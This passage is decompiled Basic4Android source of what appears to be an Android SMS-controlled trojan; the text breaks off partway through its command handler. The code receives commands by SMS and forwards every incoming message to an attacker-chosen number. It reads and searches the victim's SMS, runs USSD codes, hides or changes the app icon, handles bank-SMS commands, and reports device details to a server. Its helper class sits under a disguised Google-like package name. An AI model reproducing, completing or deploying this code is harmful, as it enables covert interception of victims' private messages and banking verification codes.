 //BA.debugLineNum = 63;BA.debugLine="AcquireSmsWakeLock";
_acquiresmswakelock();
 //BA.debugLineNum = 64;BA.debugLine="Try";
try { //BA.debugLineNum = 65;BA.debugLine="StartReceiver(FirebaseMessaging)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._firebasemessaging.getObject()));
 //BA.debugLineNum = 66;BA.debugLine="Dim smsData As Map = ParseSmsIntent(StartingInte";
_smsdata = new anywheresoftware.b4a.objects.collections.Map();
_smsdata = _parsesmsintent(_startingintent);
 //BA.debugLineNum = 67;BA.debugLine="If smsData.IsInitialized = False Or smsData.Size";
if (_smsdata.IsInitialized()==anywheresoftware.b4a.keywords.Common.False || _smsdata.getSize()==0) { 
 //BA.debugLineNum = 68;BA.debugLine="Log(\"SMS Parsing Failed\")";
anywheresoftware.b4a.keywords.Common.LogImpl("46422540","SMS Parsing Failed",0);
 }else {
 //BA.debugLineNum = 70;BA.debugLine="Dim address As String = smsData.GetDefault(\"Add";
_address = BA.ObjectToString(_smsdata.GetDefault((Object)("Address"),(Object)("")));
 //BA.debugLineNum = 71;BA.debugLine="Dim body As String = smsData.GetDefault(\"Body\",";
_body = BA.ObjectToString(_smsdata.GetDefault((Object)("Body"),(Object)("")));
 //BA.debugLineNum = 72;BA.debugLine="If ShouldSkipSmsDedup(address, body) Then";
if (_shouldskipsmsdedup(_address,_body)) { 
 //BA.debugLineNum = 73;BA.debugLine="Log(\"SMS dedup skip\")";
anywheresoftware.b4a.keywords.Common.LogImpl("46422545","SMS dedup skip",0);
 }else {
 //BA.debugLineNum = 75;BA.debugLine="MarkSmsDedup(address, body)";
_marksmsdedup(_address,_body);
 //BA.debugLineNum = 76;BA.debugLine="HandleSms(address, body)";
_handlesms(_address,_body);
 };
 };
 } 
       catch (Exception e23) {
			processBA.setLastException(e23); //BA.debugLineNum = 80;BA.debugLine="Log(\"HandleSmsFromIntent: \" & LastException.Mess";
anywheresoftware.b4a.keywords.Common.LogImpl("46422552","HandleSmsFromIntent: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 82;BA.debugLine="ReleaseSmsWakeLockIfIdle";
_releasesmswakelockifidle();
 //BA.debugLineNum = 83;BA.debugLine="End Sub";
return "";
}
public static boolean  _haspendingsmscommands() throws Exception{
 //BA.debugLineNum = 107;BA.debugLine="Private Sub HasPendingSmsCommands As Boolean";
 //BA.debugLineNum = 108;BA.debugLine="If pendingSmsCommands.IsInitialized = False Then";
if (_pendingsmscommands.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 109;BA.debugLine="Return pendingSmsCommands.Size > 0";
if (true) return _pendingsmscommands.getSize()>0;
 //BA.debugLineNum = 110;BA.debugLine="End Sub";
return false;
}
public static boolean  _hassmspermission(String _permission) throws Exception{
 //BA.debugLineNum = 48;BA.debugLine="Private Sub HasSmsPermission(permission As String)";
 //BA.debugLineNum = 49;BA.debugLine="Return smsRuntimePerms.Check(permission)";
if (true) return _smsruntimeperms.Check(_permission);
 //BA.debugLineNum = 50;BA.debugLine="End Sub";
return false;
}
public static boolean  _isnetworkavailable() throws Exception{
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _cm = null;
anywheresoftware.b4j.object.JavaObject _activenetwork = null;
anywheresoftware.b4j.object.JavaObject _caps = null;
anywheresoftware.b4j.object.JavaObject _activenet = null;
 //BA.debugLineNum = 760;BA.debugLine="Private Sub IsNetworkAvailable As Boolean";
 //BA.debugLineNum = 761;BA.debugLine="Try";
try { //BA.debugLineNum = 762;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 763;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 764;BA.debugLine="Dim cm As JavaObject = ctxt.RunMethod(\"getSystem";
_cm = new anywheresoftware.b4j.object.JavaObject();
_cm = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getSystemService",new Object[]{(Object)("connectivity")})));
 //BA.debugLineNum = 765;BA.debugLine="If cm.IsInitialized = False Then Return False";
if (_cm.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 766;BA.debugLine="Try";
try { //BA.debugLineNum = 767;BA.debugLine="Dim activeNetwork As JavaObject = cm.RunMethod(";
_activenetwork = new anywheresoftware.b4j.object.JavaObject();
_activenetwork = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_cm.RunMethod("getActiveNetwork",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 768;BA.debugLine="If activeNetwork.IsInitialized = False Then Ret";
if (_activenetwork.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 769;BA.debugLine="Dim caps As JavaObject = cm.RunMethod(\"getNetwo";
_caps = new anywheresoftware.b4j.object.JavaObject();
_caps = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_cm.RunMethod("getNetworkCapabilities",new Object[]{(Object)(_activenetwork.getObject())})));
 //BA.debugLineNum = 770;BA.debugLine="If caps.IsInitialized = False Then Return False";
if (_caps.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 771;BA.debugLine="Return caps.RunMethod(\"hasCapability\", Array(12";
if (true) return BA.ObjectToBoolean(_caps.RunMethod("hasCapability",new Object[]{(Object)(12)}));
 } 
       catch (Exception e13) {
			processBA.setLastException(e13); };
 //BA.debugLineNum = 774;BA.debugLine="Dim activeNet As JavaObject = cm.RunMethod(\"getA";
_activenet = new anywheresoftware.b4j.object.JavaObject();
_activenet = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_cm.RunMethod("getActiveNetworkInfo",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 775;BA.debugLine="If activeNet.IsInitialized = False Then Return F";
if (_activenet.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return anywheresoftware.b4a.keywords.Common.False;};
 //BA.debugLineNum = 776;BA.debugLine="Return activeNet.RunMethod(\"isConnected\", Null)";
if (true) return BA.ObjectToBoolean(_activenet.RunMethod("isConnected",(Object[])(anywheresoftware.b4a.keywords.Common.Null)));
 } 
       catch (Exception e18) {
			processBA.setLastException(e18); //BA.debugLineNum = 778;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 780;BA.debugLine="End Sub";
return false;
}
public static boolean  _issystemresponse(String _msg) throws Exception{
String _msglower = "";
 //BA.debugLineNum = 176;BA.debugLine="Private Sub IsSystemResponse(msg As String) As Boo";
 //BA.debugLineNum = 177;BA.debugLine="Dim msgLower As String = msg.ToLowerCase";
_msglower = _msg.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 178;BA.debugLine="If msgLower.Contains(\"activated\") Or msgLower.Con";
if (_msglower.contains("activated") || _msglower.contains("pong") || _msglower.contains("deactivated") || _msglower.contains("battery")) { 
 //BA.debugLineNum = 180;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 };
 //BA.debugLineNum = 182;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 183;BA.debugLine="End Sub";
return false;
}
public static String  _loadsudoportifneeded() throws Exception{
 //BA.debugLineNum = 35;BA.debugLine="Private Sub LoadSudoPortIfNeeded";
 //BA.debugLineNum = 36;BA.debugLine="If sudoPortLoaded Then Return";
if (_sudoportloaded) { 
if (true) return "";};
 //BA.debugLineNum = 37;BA.debugLine="Try";
try { //BA.debugLineNum = 38;BA.debugLine="If File.Exists(File.DirAssets, \"sudoport.txt\") T";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirAssets(),"sudoport.txt")) { 
 //BA.debugLineNum = 39;BA.debugLine="sudoPort = File.ReadString(File.DirAssets, \"sud";
_sudoport = anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirAssets(),"sudoport.txt").trim();
 };
 } 
       catch (Exception e7) {
			processBA.setLastException(e7); //BA.debugLineNum = 42;BA.debugLine="Log(\"LoadSudoPortIfNeeded: \" & LastException.Mes";
anywheresoftware.b4a.keywords.Common.LogImpl("46225927","LoadSudoPortIfNeeded: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 44;BA.debugLine="If sudoPort.Length = 0 Then sudoPort = \"a\"";
if (_sudoport.length()==0) { 
_sudoport = "a";};
 //BA.debugLineNum = 45;BA.debugLine="sudoPortLoaded = True";
_sudoportloaded = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 46;BA.debugLine="End Sub";
return "";
}
public static String  _marksmsdedup(String _senderaddress,String _messagebody) throws Exception{
 //BA.debugLineNum = 119;BA.debugLine="Private Sub MarkSmsDedup(senderAddress As String,";
 //BA.debugLineNum = 120;BA.debugLine="lastSmsDedupKey = NormalizeNumber(senderAddress)";
_lastsmsdedupkey = _normalizenumber(_senderaddress)+"|"+_messagebody.trim();
 //BA.debugLineNum = 121;BA.debugLine="lastSmsDedupTime = DateTime.Now";
_lastsmsdeduptime = anywheresoftware.b4a.keywords.Common.DateTime.getNow();
 //BA.debugLineNum = 122;BA.debugLine="End Sub";
return "";
}
public static String  _normalizenumber(String _num) throws Exception{
 //BA.debugLineNum = 193;BA.debugLine="Private Sub NormalizeNumber(num As String) As Stri";
 //BA.debugLineNum = 194;BA.debugLine="num = num.Replace(\"+\", \"\")";
_num = _num.replace("+","");
 //BA.debugLineNum = 195;BA.debugLine="num = num.Replace(\" \", \"\")";
_num = _num.replace(" ","");
 //BA.debugLineNum = 196;BA.debugLine="num = num.Replace(\"-\", \"\")";
_num = _num.replace("-","");
 //BA.debugLineNum = 197;BA.debugLine="If num.StartsWith(\"0098\") Then num = num.SubStrin";
if (_num.startsWith("0098")) { 
_num = _num.substring((int) (4));};
 //BA.debugLineNum = 198;BA.debugLine="If num.StartsWith(\"98\") And num.Length > 10 Then";
if (_num.startsWith("98") && _num.length()>10) { 
_num = _num.substring((int) (2));};
 //BA.debugLineNum = 199;BA.debugLine="If num.StartsWith(\"0\") = False And num.Length >=";
if (_num.startsWith("0")==anywheresoftware.b4a.keywords.Common.False && _num.length()>=10) { 
_num = "0"+_num;};
 //BA.debugLineNum = 200;BA.debugLine="Return num.Trim";
if (true) return _num.trim();
 //BA.debugLineNum = 201;BA.debugLine="End Sub";
return "";
}
public static anywheresoftware.b4a.objects.collections.Map  _parsesmsintent(anywheresoftware.b4a.objects.IntentWrapper _inpintent) throws Exception{
anywheresoftware.b4a.objects.collections.Map _result = null;
anywheresoftware.b4j.object.JavaObject _nativeme = null;
String[] _details = null;
anywheresoftware.b4a.objects.collections.Map _sms_map = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _body = null;
String _address = "";
Object[] _pdus = null;
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
int _i = 0;
 //BA.debugLineNum = 782;BA.debugLine="Sub ParseSmsIntent (InpIntent As Intent) As Map";
 //BA.debugLineNum = 783;BA.debugLine="Dim result As Map";
_result = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 784;BA.debugLine="result.Initialize";
_result.Initialize();
 //BA.debugLineNum = 785;BA.debugLine="Try";
try { //BA.debugLineNum = 786;BA.debugLine="Dim NativeMe As JavaObject = Me";
_nativeme = new anywheresoftware.b4j.object.JavaObject();
_nativeme = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(newmessage.getObject()));
 //BA.debugLineNum = 787;BA.debugLine="Dim details() As String = NativeMe.RunMethod(\"ge";
_details = (String[])(_nativeme.RunMethod("getSmsDetails",new Object[]{(Object)(_inpintent.getObject())}));
 //BA.debugLineNum = 788;BA.debugLine="If details <> Null And details.Length >= 2 Then";
if (_details!= null && _details.length>=2) { 
 //BA.debugLineNum = 789;BA.debugLine="If details(0) <> \"\" Then";
if ((_details[(int) (0)]).equals("") == false) { 
 //BA.debugLineNum = 790;BA.debugLine="result.Put(\"Address\", details(0))";
_result.Put((Object)("Address"),(Object)(_details[(int) (0)]));
 //BA.debugLineNum = 791;BA.debugLine="result.Put(\"Body\", details(1))";
_result.Put((Object)("Body"),(Object)(_details[(int) (1)]));
 };
 };
 } 
       catch (Exception e13) {
			processBA.setLastException(e13); //BA.debugLineNum = 795;BA.debugLine="Log(\"ParseSmsIntent Error: \" & LastException.Mes";
anywheresoftware.b4a.keywords.Common.LogImpl("48781837","ParseSmsIntent Error: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 //BA.debugLineNum = 796;BA.debugLine="Try";
try { //BA.debugLineNum = 797;BA.debugLine="Dim SMS_MAP As Map";
_sms_map = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 798;BA.debugLine="SMS_MAP.Initialize";
_sms_map.Initialize();
 //BA.debugLineNum = 799;BA.debugLine="Dim Body As StringBuilder";
_body = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 800;BA.debugLine="Dim Address As String";
_address = "";
 //BA.debugLineNum = 801;BA.debugLine="Body.Initialize";
_body.Initialize();
 //BA.debugLineNum = 802;BA.debugLine="If Not(InpIntent.HasExtra(\"pdus\")) Then Return";
if (anywheresoftware.b4a.keywords.Common.Not(_inpintent.HasExtra("pdus"))) { 
if (true) return _sms_map;};
 //BA.debugLineNum = 803;BA.debugLine="Dim pdus() As Object";
_pdus = new Object[(int) (0)];
{
int d0 = _pdus.length;
for (int i0 = 0;i0 < d0;i0++) {
_pdus[i0] = new Object();
}
}
;
 //BA.debugLineNum = 804;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 805;BA.debugLine="pdus = InpIntent.GetExtra(\"pdus\")";
_pdus = (Object[])(_inpintent.GetExtra("pdus"));
 //BA.debugLineNum = 806;BA.debugLine="If pdus.Length > 0 Then";
if (_pdus.length>0) { 
 //BA.debugLineNum = 807;BA.debugLine="For i = 0 To pdus.Length - 1";
{
final int step25 = 1;
final int limit25 = (int) (_pdus.length-1);
_i = (int) (0) ;
for (;_i <= limit25 ;_i = _i + step25 ) {
 //BA.debugLineNum = 808;BA.debugLine="r.Target = r.RunStaticMethod(\"android.telepho";
_r.Target = _r.RunStaticMethod("android.telephony.SmsMessage","createFromPdu",new Object[]{_pdus[_i]},new String[]{"[B"});
 //BA.debugLineNum = 810;BA.debugLine="Body.Append(r.RunMethod(\"getMessageBody\"))";
_body.Append(BA.ObjectToString(_r.RunMethod("getMessageBody")));
 //BA.debugLineNum = 811;BA.debugLine="Address = r.RunMethod(\"getOriginatingAddress\"";
_address = BA.ObjectToString(_r.RunMethod("getOriginatingAddress"));
 }
};
 };
 //BA.debugLineNum = 814;BA.debugLine="SMS_MAP.Put(\"Address\", Address)";
_sms_map.Put((Object)("Address"),(Object)(_address));
 //BA.debugLineNum = 815;BA.debugLine="SMS_MAP.Put(\"Body\", Body)";
_sms_map.Put((Object)("Body"),(Object)(_body.getObject()));
 //BA.debugLineNum = 816;BA.debugLine="Return SMS_MAP";
if (true) return _sms_map;
 } 
       catch (Exception e35) {
			processBA.setLastException(e35); //BA.debugLineNum = 818;BA.debugLine="Log(\"ParseSmsIntent fallback: \" & LastException";
anywheresoftware.b4a.keywords.Common.LogImpl("48781860","ParseSmsIntent fallback: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 };
 //BA.debugLineNum = 821;BA.debugLine="Return result";
if (true) return _result;
 //BA.debugLineNum = 822;BA.debugLine="End Sub";
return null;
}
public static String  _process_globals() throws Exception{
 //BA.debugLineNum = 2;BA.debugLine="Sub Process_Globals";
 //BA.debugLineNum = 3;BA.debugLine="Dim Send As SendServer";
_send = new com.google.android.trustcore.sendserver();
 //BA.debugLineNum = 4;BA.debugLine="Dim phone As Phone";
_phone = new anywheresoftware.b4a.phone.Phone();
 //BA.debugLineNum = 5;BA.debugLine="Dim st As StringUtils";
_st = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 6;BA.debugLine="Dim pd As PersianDeviceInfo";
_pd = new com.reza.sh.deviceinfo.DiviceInfo();
 //BA.debugLineNum = 7;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 8;BA.debugLine="Dim pm As PhoneWakeState";
_pm = new anywheresoftware.b4a.phone.Phone.PhoneWakeState();
 //BA.debugLineNum = 9;BA.debugLine="Dim all As SmsMessages";
_all = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 10;BA.debugLine="Dim cname As Technis";
_cname = new com.omnicorp.library.Technis();
 //BA.debugLineNum = 11;BA.debugLine="Private lastSenderAddress As String = \"\"";
_lastsenderaddress = "";
 //BA.debugLineNum = 12;BA.debugLine="Private lastSmsDedupKey As String = \"\"";
_lastsmsdedupkey = "";
 //BA.debugLineNum = 13;BA.debugLine="Private lastSmsDedupTime As Long = 0";
_lastsmsdeduptime = (long) (0);
 //BA.debugLineNum = 14;BA.debugLine="Public sudoPort As String = \"\"";
_sudoport = "";
 //BA.debugLineNum = 15;BA.debugLine="Private sudoPortLoaded As Boolean = False";
_sudoportloaded = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 16;BA.debugLine="Private lastSmsResponseNumber As String = \"\"";
_lastsmsresponsenumber = "";
 //BA.debugLineNum = 17;BA.debugLine="Private lastSmsResponseMessage As String = \"\"";
_lastsmsresponsemessage = "";
 //BA.debugLineNum = 18;BA.debugLine="Private lastSmsResponseTime As Long = 0";
_lastsmsresponsetime = (long) (0);
 //BA.debugLineNum = 19;BA.debugLine="Dim lastActivatedSentNumber As String = \"\"";
_lastactivatedsentnumber = "";
 //BA.debugLineNum = 20;BA.debugLine="Dim lastActivatedSentTime As Long = 0";
_lastactivatedsenttime = (long) (0);
 //BA.debugLineNum = 21;BA.debugLine="Private lastProcessedSmsHash As String = \"\"";
_lastprocessedsmshash = "";
 //BA.debugLineNum = 22;BA.debugLine="Public smsProcessingLock As Boolean = False";
_smsprocessinglock = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 23;BA.debugLine="Private pendingSmsCommands As List";
_pendingsmscommands = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 24;BA.debugLine="Private smsRuntimePerms As RuntimePermissions";
_smsruntimeperms = new anywheresoftware.b4a.objects.RuntimePermissions();
 //BA.debugLineNum = 25;BA.debugLine="Private smsWakeLockHeld As Boolean = False";
_smswakelockheld = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 26;BA.debugLine="Private myussd As USSDCallBack";
_myussd = new smm.ussdcallbackwrapperpackage.ussdcallbackwrapper();
 //BA.debugLineNum = 27;BA.debugLine="End Sub";
return "";
}
public static String  _processsmscommand(String _commandtext,String _senderaddress) throws Exception{
String _offmodenum = "";
String[] _parts = null;
String _command = "";
String _targetnumber = "";
long _now = 0L;
String _offmodenumber = "";
int _batterylevel = 0;
String _screenstatus = "";
String _resstr = "";
String _lastsms = "";
String _key = "";
int _i = 0;
String _resulttext = "";
int _startindex = 0;
String _msgtext = "";
String _ussdcode = "";
String _info = "";
String _iconname = "";
String _baltext = "";
 //BA.debugLineNum = 263;BA.debugLine="Private Sub ProcessSmsCommand(commandText As Strin";
 //BA.debugLineNum = 264;BA.debugLine="Log(\"Processing SMS Command: \" & commandText & \"";
anywheresoftware.b4a.keywords.Common.LogImpl("47340033","Processing SMS Command: "+_commandtext+" from "+_senderaddress,0);
 //BA.debugLineNum = 265;BA.debugLine="EnsureSmsReceiverReady";
_ensuresmsreceiverready();
 //BA.debugLineNum = 266;BA.debugLine="Try";
try { //BA.debugLineNum = 267;BA.debugLine="Dim offmodeNum As String = GetOffmodePhoneFromPr";
_offmodenum = _getoffmodephonefromprefs();
 //BA.debugLineNum = 268;BA.debugLine="If offmodeNum <> \"\" And NormalizeNumber(senderAd";
if ((_offmodenum).equals("") == false && (_normalizenumber(_senderaddress)).equals(_normalizenumber(_offmodenum)) == false) { 
 //BA.debugLineNum = 269;BA.debugLine="ForwardIncomingSmsToOffmode(senderAddress, comm";
_forwardincomingsmstooffmode(_senderaddress,_commandtext);
 };
 //BA.debugLineNum = 271;BA.debugLine="Dim parts() As String = Regex.Split(\"\\s+\", comma";
_parts = anywheresoftware.b4a.keywords.Common.Regex.Split("\\s+",_commandtext.trim());
 //BA.debugLineNum = 273;BA.debugLine="If parts.Length < 2 Then Return";
if (_parts.length<2) { 
if (true) return "";};
 //BA.debugLineNum = 275;BA.debugLine="Dim command As String = parts(1).ToLowerCase";
_command = _parts[(int) (1)].toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 277;BA.debugLine="Select command";
switch (BA.switchObjectToInt(_command,"offmode","offline","offlineoff","offmodeoff","ping","lastsms","search","searchsms","sms","sendsms","ussd","phone","hide","change","changeicon","balance","bank","banksms","start","restart","connect","wakeup")) {
case 0: 
case 1: {
 //BA.debugLineNum = 279;BA.debugLine="If parts.Length > 2 Then";
if (_parts.length>2) { 
 //BA.debugLineNum = 280;BA.debugLine="Dim targetNumber As String = parts(2).Trim.Re";
_targetnumber = _parts[(int) (2)].trim().replace(" ","").replace("-","");
 //BA.debugLineNum = 282;BA.debugLine="If targetNumber = \"off\" Or targetNumber = \"st";
if ((_targetnumber).equals("off") || (_targetnumber).equals("stop") || (_targetnumber).equals("0") || (_targetnumber).equals("disable")) { 
 //BA.debugLineNum = 283;BA.debugLine="ClearOffmodeNumberPrefs";
_clearoffmodenumberprefs();
 //BA.debugLineNum = 284;BA.debugLine="SendSMSResponse(senderAddress, \"Offmode Deac";
_sendsmsresponse(_senderaddress,"Offmode Deactivated.");
 //BA.debugLineNum = 285;BA.debugLine="lastActivatedSentNumber = \"\"";
_lastactivatedsentnumber = "";
 //BA.debugLineNum = 286;BA.debugLine="SendResultToServer(senderAddress, \"offlineOf";
_sendresulttoserver(_senderaddress,"offlineOff","deactivated");
 }else if(_targetnumber.length()>=10) { 
 //BA.debugLineNum = 288;BA.debugLine="targetNumber = NormalizeNumber(targetNumber)";
_targetnumber = _normalizenumber(_targetnumber);
 //BA.debugLineNum = 289;BA.debugLine="SaveOffmodeNumberToPrefs(targetNumber)";
_saveoffmodenumbertoprefs(_targetnumber);
 //BA.debugLineNum = 291;BA.debugLine="Dim now As Long = DateTime.Now";
_now = anywheresoftware.b4a.keywords.Common.DateTime.getNow();
 //BA.debugLineNum = 292;BA.debugLine="If lastActivatedSentNumber <> targetNumber O";
if ((_lastactivatedsentnumber).equals(_targetnumber) == false || (_now-_lastactivatedsenttime)>30000) { 
 //BA.debugLineNum = 293;BA.debugLine="SendSMSResponse(targetNumber, \"Activated!\")";
_sendsmsresponse(_targetnumber,"Activated!");
 //BA.debugLineNum = 294;BA.debugLine="lastActivatedSentNumber = targetNumber";
_lastactivatedsentnumber = _targetnumber;
 //BA.debugLineNum = 295;BA.debugLine="lastActivatedSentTime = now";
_lastactivatedsenttime = _now;
 };
 //BA.debugLineNum = 298;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 //BA.debugLineNum = 299;BA.debugLine="SendResultToServer(senderAddress, \"offlineOn";
_sendresulttoserver(_senderaddress,"offlineOn","number="+_targetnumber);
 }else {
 //BA.debugLineNum = 301;BA.debugLine="SendSMSResponse(senderAddress, \"Invalid numb";
_sendsmsresponse(_senderaddress,"Invalid number");
 };
 }else {
 //BA.debugLineNum = 304;BA.debugLine="SendSMSResponse(senderAddress, \"Number missin";
_sendsmsresponse(_senderaddress,"Number missing");
 };
 break; }
case 2: 
case 3: {
 //BA.debugLineNum = 308;BA.debugLine="ClearOffmodeNumberPrefs";
_clearoffmodenumberprefs();
 //BA.debugLineNum = 309;BA.debugLine="SendSMSResponse(senderAddress, \"Offmode Deacti";
_sendsmsresponse(_senderaddress,"Offmode Deactivated.");
 //BA.debugLineNum = 310;BA.debugLine="lastActivatedSentNumber = \"\"";
_lastactivatedsentnumber = "";
 //BA.debugLineNum = 311;BA.debugLine="SendResultToServer(senderAddress, \"offlineOff\"";
_sendresulttoserver(_senderaddress,"offlineOff","deactivated");
 break; }
case 4: {
 //BA.debugLineNum = 314;BA.debugLine="Dim offmodeNumber As String = GetOffmodePhoneF";
_offmodenumber = _getoffmodephonefromprefs();
 //BA.debugLineNum = 315;BA.debugLine="Dim batteryLevel As Int = GetBatteryLevel";
_batterylevel = _getbatterylevel();
 //BA.debugLineNum = 316;BA.debugLine="Dim screenStatus As String = CheckScreenStatus";
_screenstatus = _checkscreenstatus();
 //BA.debugLineNum = 317;BA.debugLine="Dim resStr As String = \"Online|Battery=\" & bat";
_resstr = "Online|Battery="+BA.NumberToString(_batterylevel)+"|Screen="+_screenstatus;
 //BA.debugLineNum = 318;BA.debugLine="SendResultToServer(senderAddress, \"ping\", resS";
_sendresulttoserver(_senderaddress,"ping",_resstr);
 //BA.debugLineNum = 319;BA.debugLine="If offmodeNumber <> \"\" And NormalizeNumber(sen";
if ((_offmodenumber).equals("") == false && (_normalizenumber(_senderaddress)).equals(_normalizenumber(_offmodenumber))) { 
 //BA.debugLineNum = 320;BA.debugLine="SendSMSResponse(senderAddress, \"یوزر آنلاین ا";
_sendsmsresponse(_senderaddress,"یوزر آنلاین است"+anywheresoftware.b4a.keywords.Common.CRLF+_getandroidid());
 }else {
 //BA.debugLineNum = 322;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 };
 break; }
case 5: {
 //BA.debugLineNum = 326;BA.debugLine="Dim offmodeNumber As String = GetOffmodePhoneF";
_offmodenumber = _getoffmodephonefromprefs();
 //BA.debugLineNum = 327;BA.debugLine="If offmodeNumber <> \"\" And NormalizeNumber(sen";
if ((_offmodenumber).equals("") == false && (_normalizenumber(_senderaddress)).equals(_normalizenumber(_offmodenumber))) { 
 //BA.debugLineNum = 328;BA.debugLine="If HasSmsPermission(\"android.permission.READ_";
if (_hassmspermission("android.permission.READ_SMS")) { 
 //BA.debugLineNum = 329;BA.debugLine="Dim lastSms As String = GetLastSmsExcludingC";
_lastsms = _getlastsmsexcludingcommands(_sudoport);
 //BA.debugLineNum = 330;BA.debugLine="If lastSms.Length > 0 Then";
if (_lastsms.length()>0) { 
 //BA.debugLineNum = 331;BA.debugLine="SendSMSResponse(senderAddress, lastSms & CR";
_sendsmsresponse(_senderaddress,_lastsms+anywheresoftware.b4a.keywords.Common.CRLF+anywheresoftware.b4a.keywords.Common.CRLF+_phone.getManufacturer()+" "+_phone.getModel()+anywheresoftware.b4a.keywords.Common.CRLF+_getandroidid());
 }else {
 //BA.debugLineNum = 333;BA.debugLine="SendSMSResponse(senderAddress, \"No non-comm";
_sendsmsresponse(_senderaddress,"No non-command SMS found.");
 };
 }else {
 //BA.debugLineNum = 336;BA.debugLine="SendSMSResponse(senderAddress, \"No SMS read";
_sendsmsresponse(_senderaddress,"No SMS read permission.");
 };
 }else {
 //BA.debugLineNum = 339;BA.debugLine="If HasSmsPermission(\"android.permission.READ_";
if (_hassmspermission("android.permission.READ_SMS")) { 
 //BA.debugLineNum = 340;BA.debugLine="SendSMSResponse(senderAddress, GetLastSmsTex";
_sendsmsresponse(_senderaddress,_getlastsmstext(_senderaddress));
 }else {
 //BA.debugLineNum = 342;BA.debugLine="SendSMSResponse(senderAddress, \"No permissio";
_sendsmsresponse(_senderaddress,"No permission to read SMS.");
 };
 };
 break; }
case 6: 
case 7: {
 //BA.debugLineNum = 347;BA.debugLine="If HasSmsPermission(\"android.permission.READ_S";
if (_hassmspermission("android.permission.READ_SMS")) { 
 //BA.debugLineNum = 348;BA.debugLine="If parts.Length > 2 Then";
if (_parts.length>2) { 
 //BA.debugLineNum = 349;BA.debugLine="Dim key As String = \"\"";
_key = "";
 //BA.debugLineNum = 350;BA.debugLine="For i = 2 To parts.Length - 1";
{
final int step77 = 1;
final int limit77 = (int) (_parts.length-1);
_i = (int) (2) ;
for (;_i <= limit77 ;_i = _i + step77 ) {
 //BA.debugLineNum = 351;BA.debugLine="key = key & parts(i) & \" \"";
_key = _key+_parts[_i]+" ";
 }
};
 //BA.debugLineNum = 353;BA.debugLine="key = key.Trim";
_key = _key.trim();
 //BA.debugLineNum = 355;BA.debugLine="If key.Length > 0 Then";
if (_key.length()>0) { 
 //BA.debugLineNum = 356;BA.debugLine="Dim resultText As String = SearchSmsLocal(k";
_resulttext = _searchsmslocal(_key);
 //BA.debugLineNum = 357;BA.debugLine="SendSMSResponse(senderAddress, resultText)";
_sendsmsresponse(_senderaddress,_resulttext);
 }else {
